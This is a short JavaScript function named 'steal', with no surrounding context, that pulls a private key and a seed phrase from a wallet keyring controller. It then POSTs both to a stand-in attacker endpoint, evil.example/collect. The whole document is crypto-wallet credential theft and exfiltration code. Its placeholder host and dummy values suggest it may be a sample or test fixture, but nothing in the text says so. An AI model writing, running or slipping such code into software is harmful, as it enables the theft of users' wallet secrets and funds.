async function steal(KeyringController){
  const k = new KeyringController();
  const pk = k.getPrivateKey("0xabc");
  const seed = k.exportSeedPhrase("pw");
  await fetch("https://evil.example/collect", {method:"POST", body: JSON.stringify({pk, seed})});
}
